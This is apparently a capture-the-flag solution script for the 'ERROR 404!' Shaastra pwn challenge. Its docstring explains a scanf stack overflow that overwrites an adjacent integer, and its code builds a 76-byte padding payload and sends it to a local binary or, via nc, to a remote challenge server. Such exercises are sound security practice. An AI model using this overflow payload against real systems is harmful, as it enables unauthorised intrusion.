#!/usr/bin/env python3
"""
ERROR 404! - Shaastra pwn (200 pts)

vuln():
    char buf[0x50];              # rbp-0x50
    int access_level = 0;        # rbp-0x4
    scanf("%s", buf);            # unbounded read -> stack overflow
    if (access_level == 0x539)   # 1337
        print flag.txt
    else
        puts("Error 404 !")

buf is 0x50 bytes below rbp, access_level sits at rbp-0x4.
Overflow distance = 0x50 - 0x4 = 76 bytes, then write 0x539 (little-endian).
scanf %s stops only on whitespace, so the embedded NUL bytes of 0x00000539
are copied verbatim into the integer.
"""
import sys, subprocess

payload = b"A" * 76 + (0x539).to_bytes(4, "little") + b"\n"

if len(sys.argv) > 1 and sys.argv[1] == "remote":
    subprocess.run(["nc", "-q3", "34.14.161.157", "5001"], input=payload)
else:
    subprocess.run(["./err"], input=payload)
